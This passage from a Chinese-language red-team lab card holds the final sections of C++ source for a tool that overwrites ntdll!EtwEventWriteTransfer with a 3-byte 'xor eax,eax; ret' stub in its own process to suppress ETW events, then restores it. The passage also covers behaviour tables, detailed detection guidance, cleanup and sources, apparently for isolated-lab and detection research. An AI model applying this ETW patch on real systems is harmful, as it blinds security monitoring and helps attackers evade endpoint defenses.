                     "no event gap is expected");
        // 8) 补丁后触发：桩返回 0；外部会话应看到事件 1 缺失而事件 2 仍在（transfer 模式）。
        call_transfer_event(pfn_transfer, pfn_full, cfg.trigger_full, reg,
                            "trigger.after_patch", "after patch");
        call_control_event(pfn_ctrl, reg, "after patch");
        // 9) 可选保持窗口：便于外部采集器在补丁态观察事件断档，上限 60 秒。
        if (cfg.hold_ms > 0) {
            Sleep(cfg.hold_ms);
            emit_log(kLogInfo, "INFO", "patch.hold", 0,
                     "hold window elapsed while patched: hold_ms=" + std::to_string(cfg.hold_ms));
        }
        // 10) 仅当本次真正写入过补丁才恢复原字节，避免覆盖“入口本来已是补丁态”的未知环境。
        if (patched) {
            restore_patch(export_addr, original, page.protect);
            patched = false;
            emit_log(kLogInfo, "INFO", "patch.restored", 0,
                     "original bytes restored and protection back to baseline", nullptr, kPatchLen);
            // 恢复后再触发一次，用于确认两条路径都回到可写状态。
            call_transfer_event(pfn_transfer, pfn_full, cfg.trigger_full, reg,
                                "trigger.after_restore", "after restore");
            call_control_event(pfn_ctrl, reg, "after restore");
        }
        // 正常收尾：注销自备 Provider，标记已清理。
        unregister_lab_provider(pfn_unreg, reg);
        provider_registered = false;
    } catch (...) {
        // 异常兜底：先恢复已写入的代码页原字节，再注销 Provider，避免留下半改状态。
        if (patched) {
            try {
                restore_patch(export_addr, original, page.protect);
                patched = false;
                emit_log(kLogWarn, "WARN", "patch.rollback", 0,
                         "original bytes restored after failure", nullptr, kPatchLen);
            } catch (const std::exception&) {
                emit_log(kLogError, "ERROR", "patch.rollback_failed", 3,
                         "rollback failed; terminate this lab process", "E_VERIFY: rollback failed");
            }
        }
        if (provider_registered) unregister_lab_provider(pfn_unreg, reg);
        throw;
    }
}
```
条件：见卡头前提；仅当前自有进程；`--hold-ms` 范围内保持补丁态后自动恢复；目标入口必须与磁盘副本一致或已是目标补丁字节，疑似 hook 或 RVA 不一致时拒绝写入；`--trigger-path full` 仅用于复现路径错配误判。
检测/噪声：`VirtualProtect` 对 `ntdll` 代码页的短暂 RWX 与入口 3 字节改写可被 ETW-TI/内存完整性扫描观察到；补丁前后各触发事件 1 与事件 2（外部自建会话在 transfer 模式下可见事件 1 断档、事件 2 仍在）；Provider 注册/注销产生进程内 ETW 注册痕迹；`stderr` 日志为程序自产记录。

### 11. 只读自检、用法与 `main` 入口

本段提供只读 `run_selftest`、`usage` 与 `main`：`run_selftest` 只在 `stdout` 打印将写入的目标导出、桩字节、长度、自备 Provider GUID、触发路径与配置摘要，并写 `selftest.begin`/`selftest.ok` 日志，不调用任何模块或内存 API；`usage` 列出选项与隔离默认值；`main` 先解析命令行，`--help` 直接返回 0，否则加载合并配置，按 `selftest` 选择只读自检或补丁主流程，把 `PatchError` 映射为对应退出码与 `fatal` JSONL，未预期异常兜底返回 2（`E_INTERNAL`）。

```cpp
// EtwEventWriteTransfer补丁.cpp 第 11/11 段：只读自检、用法与 main 入口
// run_selftest：只读自检；不调用 GetModuleHandleW/GetProcAddress/VirtualProtect，不改任何内存。
void run_selftest(const Config& cfg) {
    emit_log(kLogInfo, "INFO", "selftest.begin", 0, "offline etwtransfer selftest begin");
    // stdout 摘要只列出计划写入的目标、桩字节与配置，不含绝对地址与真实主机信息。
    std::printf("etwtransfer patch selftest: target=ntdll!%s patch=%s len=%zu log_level=%s "
                "guid=%s trigger_path=%s hold_ms=%lu no_memory_write=1\n",
                kTargetExport, cfg.patch_hex.c_str(), kPatchLen, cfg.log_level_name.c_str(),
                cfg.guid_text.c_str(), cfg.trigger_full ? "full" : "transfer",
                static_cast<unsigned long>(cfg.hold_ms));
    emit_log(kLogInfo, "INFO", "selftest.ok", 0, "offline selftest passed (no memory write)");
    std::printf("selftest ok\n");
}
} // namespace
// usage：打印程序用途、选项与隔离默认值；不读配置、不加载模块。
void usage() {
    std::printf("EtwEventWriteTransfer补丁.cpp - ETW ntdll!EtwEventWriteTransfer lab patch (R-C2X-196)\n");
    std::printf("usage: EtwEventWriteTransfer补丁.exe [options]\n");
    std::printf("  --selftest                  validate config and print plan only (no memory write)\n");
    std::printf("  --hold-ms <ms>              keep patch applied before auto-restore, 0..60000 (default 0)\n");
    std::printf("  --trigger-path <p>          transfer (default) or full (path mismatch demo)\n");
    std::printf("  --config <path>             JSON config path (default ./cskf.json)\n");
    std::printf("  --log-level <level>         DEBUG/INFO/WARN/ERROR (default INFO)\n");
    std::printf("  --patch-bytes <hex>         exactly 3 bytes, default 31 C0 C3 (xor eax,eax; ret)\n");
    std::printf("  --verify-provider-guid <u>  36-char UUID of lab manifest provider\n");
    std::printf("  --help                      show this help and exit 0\n");
    std::printf("env: CSKF_CONFIG, CSKF_LOG_LEVEL, CSKF_PATCH_BYTES, CSKF_VERIFY_PROVIDER_GUID\n");
    std::printf("exit codes: 0 OK, 1 ARG/NOT_FOUND, 2 INTERNAL, 3 JSON/VERIFY, 4 PERM\n");
}
// main：解析参数、加载并合并配置、执行自检或补丁流程，把受控/未预期异常映射为 D02 退出码。
int main(int argc, char** argv) {
    try {
        // 命令行解析失败在 CLI 层抛 E_ARG；--help 不读配置、不加载模块。
        CliOptions cli = parse_args(argc, argv);
        if (cli.help) { usage(); return 0; }
        // 配置加载可能抛 E_ARG/E_JSON/E_VERIFY/E_PERM/E_INTERNAL，由下方 catch 统一记录 fatal。
        Config cfg = build_config(cli);
        g_log_level = cfg.log_level;
        if (cfg.selftest) run_selftest(cfg);
        else run_patch(cfg);
        return 0;
    } catch (const PatchError& e) {
        // 受控错误：日志只含短码与原因，不打印配置原文、GUID 之外的敏感信息或内存地址。
        emit_log(kLogError, "ERROR", "fatal", e.rc, "aborted", (e.err + ": " + e.msg).c_str());
        return e.rc;
    } catch (const std::exception& e) {
        // 未预期标准异常归 E_INTERNAL(2)，只记录 what 文本。
        emit_log(kLogError, "ERROR", "fatal", 2, "aborted",
                 (std::string("E_INTERNAL: ") + e.what()).c_str());
        return 2;
    } catch (...) {
        // 兜底未知异常同样归 E_INTERNAL(2)，不向上层漏出未定义行为。
        emit_log(kLogError, "ERROR", "fatal", 2, "aborted", "E_INTERNAL: unknown exception");
        return 2;
    }
}
```
条件：见卡头前提；`--help` 不读配置直接退出 0；`--selftest` 不调用模块/内存 API；正常模式先恢复原字节再退出，异常模式由 `catch` 尝试恢复；显式配置缺失/格式非法退出 1，JSON/校验失败退出 3，权限被拒退出 4，未预期异常兜底退出 2。
检测/噪声：`--help` 与 `--selftest` 不产生内存改写、Provider 注册或事件触发；运行编译产物本身可能被 Sysmon 1/4688 记录（若存在进程创建审计）；`fatal` 日志为程序自产 `stderr` JSON Lines，不含凭据、密钥或完整测试负载。

## 预期行为与失败分支

正常链路（仅当前自有进程）：`GetModuleHandleW(L"ntdll.dll")` 取已加载模块并核对路径为 System32 → `GetProcAddress("EtwEventWriteTransfer")` 并确认地址落在 `ntdll` 映像内、运行时 RVA 与磁盘导出 RVA 一致 → `VirtualQuery` 基线与磁盘 `ntdll` 导出首 3 字节校验 → 注册 `<VERIFY_PROVIDER_GUID>` 自备 manifest Provider → 触发事件 1（Transfer 路径）与事件 2（`EtwEventWrite` 路径）补丁前基线 → 保存原首 3 字节并写入 `<PATCH_BYTES>`（默认 `31 C0 C3`，返回 `ERROR_SUCCESS`），按 `old` 还原保护并 `FlushInstructionCache` → 补丁后再触发事件 1 与事件 2（外部会话应看不到事件 1、仍看到事件 2）→ 可选 `--hold-ms` 保持窗口 → 恢复原首 3 字节并再次触发（事件 1、2 均重现）→ 注销 Provider 退出 0。外部隔离靶场自建会话启用 `<VERIFY_PROVIDER_GUID>` 并加载同一份测试 manifest 时，应观察到“事件 1 补丁前出现、补丁后缺失、恢复后出现；事件 2 三段均出现”；若没有会话监听或 `Level`/`Keyword`/Filter 不匹配，两段调用同样返回 0 但无可见事件，须分开判断。

| 情况 | 程序行为 | 退出码 | 短码/日志 |
| --- | --- | --- | --- |
| `--help` / `-h` | 打印用法与隔离默认值，不读配置、不加载模块、不写内存 | 0 | `E_OK` |
| `--selftest` | 四层配置合并与校验后输出计划摘要（目标导出、桩字节、长度、日志级别、自备 GUID、触发路径、保持毫秒），不调用模块/内存 API、不注册 Provider | 0 | `E_OK`（`selftest.begin`/`selftest.ok`） |
| 正常补丁流程 | 导出存在且 RVA/入口与磁盘一致：备份→写桩→两段触发对照→恢复原字节→注销 Provider | 0 | `E_OK`（`export.resolved`/`patch.applied`/`patch.restored`） |
| 入口已是 `<PATCH_BYTES>` | 记录 `patch.already_patched`，跳过写入，不恢复也不覆盖未知环境；仍注册 Provider 触发后注销 | 0 | `E_OK`（幂等） |
| `EtwEventWriteTransfer` 导出缺失 | 写 `export.absent`（WARN，`rc=1`），提示对照其它 ETW 变体卡，不写任何内存 | 1 | `E_NOT_FOUND`（`fatal`） |
| 导出被转发或已 hook：磁盘导出为 forwarder、运行时 RVA 与磁盘不一致、入口首 3 字节与磁盘不一致且不等于 `<PATCH_BYTES>` | 分别写 `rva.mismatch`/`hook.reject`，记录内存与磁盘首 3 字节十六进制后拒绝写入，避免覆盖 `E9 rel32`/`FF 25` 跳转前缀造成指令错位或破坏第三方钩子 | 3 | `E_VERIFY`（`rva.mismatch`/`hook.reject`/`fatal`） |
| `--trigger-path full` 路径错配演示 | 仍只补丁 `EtwEventWriteTransfer`，测试事件 1 改走 `EtwEventWriteFull`，写 `path.mismatch` WARN；事件 1 三段均出现，据此判断“补丁无效”属误判 | 0 | `E_OK`（`path.mismatch`）；若清单宏实际走 Full 而测试走 Transfer，同样出现无断档误判 |
| `ntdll` 不在 System32、导出地址在 `ntdll` 映像外、磁盘 PE/节表/导出表解析失败 | 在改页保护前拒绝；不注册 Provider、不写内存 | 3 | `E_VERIFY`（`fatal`） |
| 入口页非 `MEM_COMMIT`/`MEM_IMAGE`/可执行，或为 GUARD/NOACCESS | `query_executable_page` 拒绝，不调用 `VirtualProtect` | 3 | `E_VERIFY`（`fatal`） |
| `VirtualProtect` 改 RWX 或还原保护被拒（`ERROR_ACCESS_DENIED`/`ERROR_NOACCESS`） | 映射为权限错误；若发生在写入后，`apply_patch` 尝试按保存原字节回滚 | 4 | `E_PERM`（`fatal`） |
| 写入后回读字节不符或页保护未回到 `old` | 判定校验失败，`apply_patch` 尝试回滚原字节并记 `patch.rollback`；回滚也失败则记 `patch.rollback_failed` | 3 | `E_VERIFY`（`patch.rollback`/`fatal`） |
| `EtwEventRegister` 返回非 0 或句柄为 0；事件 1/2 触发返回非 0 | 抛出 `E_VERIFY`；若此前已写入补丁，`catch` 先恢复原字节再注销 Provider | 3 或 4 | `E_VERIFY`（`patch.rollback`/`fatal`）；若恢复被拒可为 `E_PERM` |
| 补丁后保持窗口被终止或发生其它异常 | 程序内 `catch` 尝试恢复原字节并注销 Provider；若进程被强杀，补丁随进程退出消失，自建靶场可直接重启进程或回滚快照 | 由终止方式决定 | `patch.rollback` / `patch.rollback_failed`（如运行） |
| 显式 `--config`/`CSKF_CONFIG` 不存在、未知参数/缺值、`log_level` 非枚举、`patch_bytes` 非 3 字节十六进制、`verify_provider_guid` 非 36 字符 UUID、`trigger_path` 非枚举、`--hold-ms` 越界 | 配置或参数校验失败 | 1 | `E_ARG`（`fatal`） |
| JSON 语法错误、BOM、空文件、非 UTF-8、重复键、顶层非对象、尾随内容、超 1 MiB；已知字段类型非字符串 | 文件层/字段校验失败 | 3 | `E_JSON` / `E_VERIFY`（`fatal`） |
| 配置文件读取被拒；磁盘 `ntdll` 读取被拒 | 权限错误 | 4 | `E_PERM`（`fatal`） |
| 其它 I/O、`VirtualQuery`/`FlushInstructionCache` 非权限失败、未预期异常 | 系统错误或兜底 `E_INTERNAL` | 2 | `E_INTERNAL`（`fatal`） |

## 对应检测观测

以下观测点按库内 [检测映射](../../../../检测响应/终端检测机制深挖/ETW架构与绕过/检测映射.md) 第 2.3、3.2、3.3、5 节、[机制与源码拆解](../../../../检测响应/终端检测机制深挖/ETW架构与绕过/机制与源码拆解.md) 第 3.3–3.4、6.1 节与 [ETW 架构与绕过来源说明](../../../../参考资料/来源说明/红队与对抗/ETW架构与绕过.md) 整理；本卡只做文档核对，未在实机采集事件，事件号、字段与规则阈值需在目标 Windows 版本核对，库内该卡专属检测规则名与映射条目**写卡时回填**。

- **`ntdll` 代码页改写与跨视角导出口比对**：本卡把 `EtwEventWriteTransfer` 入口首 3 字节改为 `31 C0 C3`（等价编码 `33 C0 C3`，规则应同时覆盖）。静态文件哈希对“仅进程内存改写、磁盘不改”无效；检测需比较**运行中进程**的 `ntdll.dll` 内存映像与可信副本：从 `\KnownDlls\ntdll.dll` 节对象或 System32 磁盘 PE 导出表取原 prologue，与目标进程 `ReadProcessMemory` / PPL 驱动读取的入口 3 字节比较，或计算 `.text` 哈希、扫描导出函数入口（pe-sieve、Moneta 类思路）。同时检查 `VirtualQuery` 的 `MEMORY_BASIC_INFORMATION.Protect`：`VirtualProtect` 把 `MEM_IMAGE` 代码页短暂改为 `PAGE_EXECUTE_READWRITE`（`0x40`）再还原（通常 `0x20`），10–100 ms 轮询可能错过 RWX 窗口。跨视角比对还应核对导出 RVA 是否与磁盘一致（捕获 API 集转发/重定向）。误报来自合法 EDR/反作弊内联钩子、Windows 更新后的映像差异、调试器断点（`0xCC`）与其它 ETW 绕过工具，须结合模块路径、导出表完整性与调用栈判断，对应规则名与阈值**写卡时回填**。

- **清单 provider 事件缺失而 `EtwEventWrite` 路径事件仍在**：这是本卡的核心判读面。外部隔离靶场自建会话同时启用自备 `<VERIFY_PROVIDER_GUID>` 与测试 manifest、且过滤覆盖 `Level=4`/`Keyword=0x1` 时，`trigger.before`/`trigger.after_restore` 对应事件 1（Transfer 路径）出现，`trigger.after_patch` 对应事件 1 缺失，而事件 2（`EtwEventWrite` 路径）三段均出现，且会话 `EventsLost`/`RealTimeBuffersLost` 不增、`EventEnabled` 仍可能为真。`--trigger-path full` 时事件 1 三段均在，用来排除“采集会话未启用/过滤错配”与“路径错配”造成的误判。该判读依赖目标构建上清单写宏确实经 `ntdll!EtwEventWriteTransfer`，须按版本与调用栈核对；若内核 Provider、ETW-TI、Sysmon 与 `EtwEventWrite` 路径事件均正常而仅 Transfer 路径断档，比“所有 ETW 事件消失”更能指向单出口补丁。对应规则名与阈值**写卡时回填**。

- **ETW-TI 与内核内存保护观测面**：`Microsoft-Windows-Threat-Intelligence`（`{F4E1897C-BB5D-5668-F1D8-040F4D8DD344}`）内核内存保护类事件可记录对 `ntdll` `MEM_IMAGE` 页的 `VirtualProtect`/`NtProtectVirtualMemory` 调用，通常带 `BaseAddress`、`RegionSize`、`OldProtect`/`NewProtect` 与 `CallStack`/`Rip`（字段随 Windows build 变化）；订阅 TI 需要 Anti-Malware PPL 或更高权限（见 [EtwTiViewer-ETW-TI 消费与驱动转发拆解注释 04](../../../../检测响应/终端检测机制深挖/内核回调与驱动检测/拆解注释/04-EtwTiViewer-ETW-TI消费与驱动转发.md)）。本卡进程不跨进程，**不会**触发 Sysmon 8（`CreateRemoteThread`）或 10（`ProcessAccess`）；Sysmon 本身没有通用的“页保护切换”事件，不能凭“Sysmon 无告警”判断无补丁。

- **进程内 Provider 注册、字符串线索与宿主事件**：程序调用 `ntdll!EtwEventRegister` 注册自备 GUID、调用 `EtwEventWriteTransfer`/`EtwEventWrite` 触发测试事件，再 `EtwEventUnregister`；内核 ETW 会话若启用 Provider 注册追踪，或 EDR 监控这些调用，可见短生命周期自备 Provider。`EtwEventWriteTransfer` 的 ASCII/UTF-16 字符串出现在样本内存或二进制中是动态解析线索（[检测映射](../../../../检测响应/终端检测机制深挖/ETW架构与绕过/检测映射.md) 第 3.2 节），但合法程序亦会调用该 API，需与 `ntdll` 代码页改写或 `VirtualProtect` 行为关联。运行编译产物可见进程创建（Sysmon 1 的 `Image`/`CommandLine`/`ParentImage`/`Hashes`，安全日志 4688，若启用相应审计）；`ntdll.dll` 启动即已加载，补丁不产生新的 `ImageLoad`（Sysmon 7），也一般不产生 Sysmon 11 文件事件（除读取配置/磁盘 `ntdll` 与 `stderr` 重定向）。字段与采集基线见 [Sysmon 日志采集 README](../../../../检测响应/Sysmon日志采集/README.md)、[Windows 日志分析](../../../../检测响应/Windows日志分析/README.md)；规则方向见 [Sigma 规则 README](../../../../检测响应/Sigma规则/README.md)、[YARA 文件规则 README](../../../../检测响应/YARA文件规则/README.md)。

- **ATT&CK 回填与误报面**：本卡对应 **`T1562.006` Impair Defenses: Indicator Blocking**（<https://attack.mitre.org/techniques/T1562/006/>），库内 [检测映射](../../../../检测响应/终端检测机制深挖/ETW架构与绕过/检测映射.md) 第 2.3、3.2 节将 `EtwEventWrite` 系列入口字节、`ntdll` 代码页权限变更与事件缺口列为观测点，第 5 节给出固定基线、采集端校验与对照样本的隔离验证设计；本卡沿用并链接该映射，专属规则名与阈值**写卡时回填**。误报来自合法 EDR/反作弊内联钩子、Windows 构建热补丁/版本差异、清单宏实际走 `EtwEventWriteFull` 造成路径错配、正常无会话监听导致“无事件但返回 0”、会话 Level/Keyword/Filter 与 `EVENT_ENABLE_PROPERTY_EXCLUDE_INPRIVATE` 设计性排除、以及采集器自身故障。建议以“同进程 `ntdll` 导出入口字节 + 页保护变更 + Transfer 路径事件相对 Write 路径断档 + 内核/系统 Provider 仍正常”多源关联，不把单点现象作为定性依据。

## 清理与回滚

- **程序内自动恢复**：正常路径在保持窗口结束后调用 `restore_patch` 把保存的原首 3 字节写回入口，按 `old` 还原页保护并回读校验；任一步骤失败时 `catch` 先尝试恢复原字节再注销 Provider；`apply_patch` 写入失败也会先按保存的原字节尝试回滚并记 `patch.rollback`。入口本来已是 `<PATCH_BYTES>` 时程序不写也不“恢复”，避免覆盖他人已打补丁；如需处理这种环境，应在隔离快照中确认来源后单独处置。
- **进程退出即回滚内存**：补丁只存在于当前自有进程的 `ntdll` 内存映像中，不修改磁盘 `System32\ntdll.dll`，不写注册表、服务、计划任务或启动项，不启停系统 ETW 会话。即使程序被强制终止或 `--hold-ms` 期间被杀，补丁也只随该进程退出而消失；若 `patch.rollback_failed` 出现或恢复函数本身被拒（例如页保护异常），终止该自有靶场进程或回滚测试虚拟机快照即可，不手工编辑系统 DLL。自备测试 Provider 的注册同样随进程退出释放；正常路径会显式 `EtwEventUnregister`。
- **复验方法**：运行 `EtwEventWriteTransfer补丁.exe --selftest` 确认配置与计划输出且退出 0；正常流程后检查 `stderr` 最后阶段日志（成功应含 `patch.restored`、`trigger.after_restore`、`provider.unregistered`，失败含 `patch.rollback` 或 `fatal`）；在隔离靶场用新进程或外部只读采集器比较运行中与磁盘/KnownDlls 的 `ntdll!EtwEventWriteTransfer` 入口字节与导出 RVA，确认补丁窗口外首 3 字节回到原值；若启用了自建 ETW 会话，确认已停止且 `.etl` 归档按需删除，并核对事件 1 在三段中的计数与事件 2 的稳定性。
- **删除测试产物与恢复环境**：删除编译产生的 `EtwEventWriteTransfer补丁.exe`、`.obj`、重定向的 `stderr` 日志与临时 `cskf.json`，清理采集到的 `.etl`/`.evtx` 副本与临时 manifest 文件；清除测试 shell 中临时设置的 `CSKF_CONFIG`、`CSKF_LOG_LEVEL`、`CSKF_PATCH_BYTES`、`CSKF_VERIFY_PROVIDER_GUID`（PowerShell `Remove-Item Env:CSKF_*`；Bash `unset CSKF_CONFIG CSKF_LOG_LEVEL CSKF_PATCH_BYTES CSKF_VERIFY_PROVIDER_GUID`）；若为查看事件断档修改过主机 ETW 会话、Sysmon 配置或临时注册了测试 manifest，用备份配置恢复并复验；核对仓库只保留本卡 Markdown，无二进制、日志、配置或清单残留。

## 来源与许可

### 库内文件

- [数据契约](../../../../../项目文档/数据契约.md)（代码卡格式、代码单元、收尾四节与写入边界）、[写作规范](../../../../../项目文档/写作规范.md)（写法与详尽注释要求）、[代码卡组装公共约定](../../../../../项目文档/代码卡组装/公共约定.md)（R-C2X-D02：占位符、四层注入、JSON Lines 字段、退出码 0–4 与依赖基线）、[RED-C2X-HANDOFF.md](../../../../../RED-C2X-HANDOFF.md)（R-C2X-196 需求行；本次按限制只写卡文件，未改清单与其他文件）。
- [ETW 架构与绕过：机制与源码拆解](../../../../检测响应/终端检测机制深挖/ETW架构与绕过/机制与源码拆解.md) 第 3.3–3.4、6.1 节、[检测映射](../../../../检测响应/终端检测机制深挖/ETW架构与绕过/检测映射.md) 第 2.3、3.2、3.3、5 节、[来源说明：ETW架构与绕过](../../../../参考资料/来源说明/红队与对抗/ETW架构与绕过.md)：ETW Provider 写入分层、`EtwEventWrite` 系列入口补丁与观测面、许可范围（静态阅读，未实机验证）。
- 同主题已交付参考卡：[ETW EtwEventWriteString 补丁](EtwEventWriteString补丁.md)（R-C2X-195，3 字节桩、磁盘 PE 导出表比对与 hook 拒绝分支）、[ETW EtwEventWrite 补丁](../../../../检测响应/免杀与终端规避/代码卡/规避/ETW/EtwEventWrite补丁.md)（R-C2X-31）、[ETW EtwEventWriteFull 与 NtTraceEvent 变体](../../../../检测响应/免杀与终端规避/代码卡/规避/ETW/NtTraceEvent与EtwEventWriteFull.md)（R-C2X-32，各用户态写入导出差异与调用链约定）。
- 归档官方文档（库内原文）：[EventWriteTransfer function](../../../../检测响应/终端检测机制深挖/ETW架构与绕过/上游原文/sdk-api/sdk-api-src/content/evntprov/nf-evntprov-eventwritetransfer.md) 第 65–188 行（参数、`ERROR_SUCCESS` 语义、清单框架调用关系与 `EventWriteEx` 等价说明）、[EventWrite function](../../../../检测响应/终端检测机制深挖/ETW架构与绕过/上游原文/sdk-api/sdk-api-src/content/evntprov/nf-evntprov-eventwrite.md)、[Writing Manifest-based Events](../../../../检测响应/终端检测机制深挖/ETW架构与绕过/上游原文/win32/desktop-src/ETW/writing-manifest-based-events.md)、[Writing Related Events in a Manifest-Based Provider](../../../../检测响应/终端检测机制深挖/ETW架构与绕过/上游原文/win32/desktop-src/ETW/writing-related-events-in-a-manifest-base-provider.md)。
- 检测与采集入口：[Sysmon 日志采集 README](../../../../检测响应/Sysmon日志采集/README.md)、[Windows 日志分析](../../../../检测响应/Windows日志分析/README.md)、[Sigma 规则 README](../../../../检测响应/Sigma规则/README.md)、[YARA 文件规则 README](../../../../检测响应/YARA文件规则/README.md)、[EtwTiViewer-ETW-TI 消费与驱动转发拆解注释 04](../../../../检测响应/终端检测机制深挖/内核回调与驱动检测/拆解注释/04-EtwTiViewer-ETW-TI消费与驱动转发.md)。

### 官方文档、标准与外部出处（取得日期 2026-12-23）

| 标题 | 发布者 | 原始地址 | 版本/说明 | 许可 |
| --- | --- | --- | --- | --- |
| EventWriteTransfer function (evntprov.h) | Microsoft（MicrosoftDocs/sdk-api） | <https://learn.microsoft.com/en-us/windows/win32/api/evntprov/nf-evntprov-eventwritetransfer> | 库内归档 commit `656e9656bfaef34dd29cd7ee9e1146aec17e924c`，文档 `ms.date 12/05/2018`；无会话监听也返回 `ERROR_SUCCESS` | 文档 CC BY 4.0 |
| Writing Related Events in a Manifest-Based Provider | Microsoft（win32/desktop-src） | <https://learn.microsoft.com/en-us/windows/win32/etw/writing-related-events-in-a-manifest-base-provider> | 库内归档 commit `bc82a65f74ef2c4f2f44a3d7db5f7cfebfdc3583`，说明 `EventWriteTransfer` 与关联 ActivityId 的用途 | 文档 CC BY 4.0 |
| EventRegister function (evntprov.h) | Microsoft（MicrosoftDocs/sdk-api） | <https://learn.microsoft.com/en-us/windows/win32/api/evntprov/nf-evntprov-eventregister> | 库内归档；`RegHandle` 与 Provider 注册语义 | 文档 CC BY 4.0 |
| VirtualProtect function (memoryapi.h) | Microsoft | <https://learn.microsoft.com/en-us/windows/win32/api/memoryapi/nf-memoryapi-virtualprotect> | 页保护修改与旧保护输出；按 4 KiB 页粒度生效 | 文档 CC BY 4.0 |
| FlushInstructionCache function (processthreadsapi.h) | Microsoft | <https://learn.microsoft.com/en-us/windows/win32/api/processthreadsapi/nf-processthreadsapi-flushinstructioncache> | 刷新当前进程指令缓存；x64 一致性说明以官方页为准 | 文档 CC BY 4.0 |
| Windows SDK / MSVC 工具集下载与版本说明 | Microsoft | <https://learn.microsoft.com/en-us/windows/apps/windows-sdk/downloads> ；<https://visualstudio.microsoft.com/vs/> | Windows SDK 10.0.22621；MSVC 19.3x（按 D02 第 8 节基线，实际以 `cl` 输出为准） | 官方文档与工具许可见对应页面 |
| MITRE ATT&CK T1562.006 Impair Defenses: Indicator Blocking | The MITRE Corporation | <https://attack.mitre.org/techniques/T1562/006/> | 页面版本以官方站点为准 | CC BY-SA 4.0（编号与名称仅作出处标注） |

### 许可

本卡文字与所附 C++17 单文件源码为项目原创内容，采用 MIT 许可（项目补写）。文中引用的 Microsoft 产品名称、API 名称、PE 结构名、事件 GUID、MITRE ATT&CK 编号与 URL 归各自发布方所有，仅作出处标注与事实核对；上游归档文档按各自许可保留，本卡未复制第三方源码。文中固定测试 Provider/Activity GUID、ASCII 测试标记与示例时间戳、RVA、字节均为隔离靶场占位或虚构值，不含真实域名、公网 IP、地址、令牌、凭据、密钥与恶意载荷。

取得日期：2026-12-23。
